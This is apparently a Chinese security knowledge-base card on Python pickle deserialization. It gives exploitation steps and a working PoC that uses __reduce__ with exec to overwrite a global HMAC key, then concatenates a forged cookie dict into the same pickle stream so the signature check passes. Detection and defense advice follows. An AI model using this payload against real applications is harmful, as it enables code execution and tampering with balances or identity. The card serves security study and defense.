---
id: web-python-deserialization-pickle-exec-global-key-overwrite-hmac-cookie-forge
title: pickle 反序列化 exec 覆盖应用全局 HMAC 密钥：流拼接同请求伪造签名 cookie 绕过完整性校验
type: scenario
domain: web
path: web/python/deserialization
technique: pickle-exec-global-key-overwrite-hmac-cookie-forge
tags:
- python
- pickle
- deserialization
- hmac
- key-overwrite
- cookie-forgery
- integrity-bypass
- stream-concatenation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1212
  verified_at: '2026-12-14T04:03:04+08:00'
  notes: 已对照原文全文与全部11张图片核对：__reduce__ 返回 exec 加 global key 覆盖 Flask 模块全局 HMAC 密钥、流拼接去掉首流 STOP 与次流 PROTO 头使同一 pickle.loads 先覆盖密钥再返回伪造 dict、同请求验签与重签，均与原文一致；PoC 中 digestmod 显式写 md5 与原文 hmac.new 默认行为等价。未复现实测，原文最终拿到 flag 的回显已核对图片。
url: /docs/web/python/deserialization/web-python-deserialization-pickle-exec-global-key-overwrite-hmac-cookie-forge/
draft: false
kb_aliases:
- pickle 覆盖签名密钥
- 反序列化改写 HMAC key
- pickle 流拼接返回伪造对象
- global key 覆盖
- 同请求伪造签名 cookie
---

## 一句话结论

当 Python 应用把 HMAC/会话签名密钥保存在模块全局变量中，且在同一请求内先 `pickle.loads` 用户可控 cookie、再用该密钥验签并签名响应时，攻击者可在 pickle 的 `__reduce__` 里用 `exec("global key;key=b'...'")` 把全局密钥改写为自己选定的值，并把伪造状态 dict 的序列化流拼接在同一 pickle 流之后，使反序列化既执行了改密钥的副作用、又返回攻击者构造的对象；应用随后用被改写的密钥为伪造对象签名/校验，攻击者即可绕过完整性校验篡改余额、身份等状态。

## 原理

- `pickle` 反序列化时若遇到 `__reduce__` 返回的 `(callable, args)` 会执行 `callable(*args)`（`R`/REDUCE 指令）。令其返回 `(exec, ("global key;key=b'...'",))`，`exec` 在目标进程内执行任意 Python；`global key` 声明使赋值写入模块全局命名空间，从而覆盖应用运行时的签名密钥。
- 若在函数内部直接写 `key = ...` 而不加 `global`，赋值只会落在局部命名空间，反序列化结束后全局 `key` 不变——这是该手法最常见的踩坑点（`pickle.loads` 在业务函数内部被调用，普通赋值改不到模块全局）。
- 目标应用的典型逻辑是：`cookies = pickle.loads(base64.b64decode(cookie))` → 取出 `anti_tamper_hmac` 字段 → 用模块全局 `key` 做 `hmac.new(key)` 校验 → 业务处理 → 再用同一个 `key` 给新 cookie 签名并通过 `Set-Cookie` 返回。密钥被覆盖后，本次请求的验签和签名都使用攻击者已知的密钥。
- 但 `exec` 的返回值是 `None`，而业务代码需要反序列化结果是 dict 才能继续处理；`__reduce__` 里又无法让 `pickle.loads` 返回别的对象。解决办法是**流拼接**：`pickle.loads` 顺序执行输入中的所有 opcode，遇 `.`（STOP）即返回栈顶。去掉第一个流末尾的 `.`，再去掉第二个流的 PROTO 头（协议 2+ 的 `\x80\x03`/`\x80\x04`/`\x80\x05` 两字节；协议 0 无此头），直接拼接，第一个流的副作用（覆盖密钥）先执行，第二个流构造的 dict 成为最终反序列化返回值。两个流的 memo 索引（`q\x00` 等）会复用同名键，因第一个流在拼接点之后不再使用自己的 memo，不会冲突。
- 由于覆盖后的密钥只在执行覆盖的那个进程/请求内可靠生效（多 worker 部署下后续请求可能落到仍持原密钥的进程），攻击者必须把伪造数据与覆盖密钥的载荷放在**同一请求**中发送：同一次 `pickle.loads` 里先覆盖密钥，再返回伪造 dict，应用随即用新密钥验签通过并处理伪造状态。

## 触发条件

- 存在用户可控的 `pickle.loads`（cookie、参数、缓存、队列等），且反序列化发生在验签/签名之前。
- 应用用模块级全局变量保存 HMAC/会话签名密钥，并在同一请求内、反序列化之后用该变量验签或签名响应。
- pickle 反序列化未使用受限 `Unpickler.find_class` 白名单（本手法依赖 `exec` 可被调用）。
- 业务依赖反序列化结果的具体类型/结构（如 dict），因此需要流拼接同时满足“副作用 + 返回值”。

## 利用步骤

1. 观察 cookie/参数是否为 base64 的 pickle 数据，解码反序列化确认结构（如 `{'money': 500, 'history': [], 'anti_tamper_hmac': '<hex>'}`），确认带 HMAC 字段且由服务端密钥签名。
2. 构造第一个流：定义类，`__reduce__` 返回 `(exec, ("global key;key=b'<新密钥>'",))`，`pickle.dumps` 得到以 `.` 结尾的字节串。
3. 构造第二个流：用新密钥对伪造状态 dict（如余额改为大额，先不含 HMAC 字段）计算 HMAC，把 hex 摘要写入 `anti_tamper_hmac` 后 `pickle.dumps` 该 dict。
4. 拼接：`first[:-1] + second[2:]`（去掉第一个流的 STOP 与第二个流的 PROTO 头），base64 编码后作为 cookie 发送。
5. 在同一请求中触发业务动作（如购买高价商品）：服务端先执行 `exec` 覆盖全局 `key`，`pickle.loads` 返回伪造 dict，随后用新 `key` 验签通过并处理伪造余额。
6. 响应 `Set-Cookie` 会被服务端用新密钥签名，可解码查看被更新后的状态；若目标把敏感结果写回 cookie/页面即可直接获得。

## PoC

```python
import pickle, base64, hmac

NEW_KEY = b'66666666666666666666666666666666'

class KeyOverwrite:
    def __reduce__(self):
        # global 声明必不可少：pickle.loads 在业务函数内执行，不加 global 只改局部变量
        return (exec, ("global key;key=b'66666666666666666666666666666666'",))

first = pickle.dumps(KeyOverwrite())          # 末尾带 STOP '.'
state = {"money": 10000, "history": []}
state["anti_tamper_hmac"] = hmac.new(NEW_KEY, str(state).encode(), 'md5').hexdigest()
second = pickle.dumps(state)                  # 以 PROTO 头 \x80\x03 等开头

payload = first[:-1] + second[2:]             # 去掉 STOP 与 PROTO 头后拼接
print(base64.b64encode(payload).decode())
```

说明：`hmac.new` 的 digestmod 需与目标一致（示例为 md5，`str(state)` 的键顺序按目标 Python 的 dict 顺序构造）；协议版本不同时第二个流的头部长度按实际 PROTO 指令裁剪。服务端等价逻辑：

```python
cookies = pickle.loads(base64.b64decode(cookie))  # 覆盖 key 并返回伪造 dict
digest = cookies["anti_tamper_hmac"]; del cookies["anti_tamper_hmac"]
h = hmac.new(key)                                  # key 已被改写为新密钥
h.update(str(cookies).encode())
if not hmac.compare_digest(h.digest().hex(), digest):
    cookies = {"money": 500, "history": []}        # 校验失败回退
# 校验通过后按 cookies["money"] 处理业务，并用新 key 重新签名
```

## 变体与关联

- 无 `R` 指令过滤更严时：可用 `GLOBAL`+`BUILD` 直接改写模块全局变量（见 [[web-python-deserialization-pickle-global-module-state-tamper-bypass]]），不调用 `exec` 也能覆盖密钥/配置。
- 密钥来源不同：密钥来自被反序列化对象自身时，属于自签名问题（见 [[web-python-deserialization-pickle-self-secret-signature-bypass]]）；本卡是覆盖进程内服务端全局密钥。
- 覆盖对象可扩展到 Flask `secret_key`、JWT 签名密钥、加密盐等所有“运行时可变全局”；流拼接原语也可用于任意“执行副作用 + 返回指定对象”的 pickle 场景。
- 边界：若应用先验签后反序列化、密钥每请求从环境变量/配置重新读取、或使用 `find_class` 白名单禁止 `exec`，本链不成立；多进程/多 worker 下覆盖只在执行请求的进程内生效，故必须同请求携带伪造数据。

## 检测与防御

- 防御：绝不 `pickle.loads` 不可信数据；必须使用时采用 `Unpickler.find_class` 严格白名单（禁止 `builtins.exec/eval` 等）。
- 防御：先验签后反序列化；签名密钥只从不可变配置读取（每请求重新读取，不缓存为可变全局），且签名覆盖全部字段。
- 检测：请求 cookie/参数为 base64 pickle 且载荷中出现 `exec`、`global`、`builtins` 等 opcode/字符串；同一请求同时包含代码执行特征与业务状态字段；服务端响应 `Set-Cookie` 签名与历史值不一致或 HMAC 校验失败回退日志。
- 检测：Python 进程运行时关键全局变量（密钥）被修改，可对签名密钥做启动时快照并周期比对。
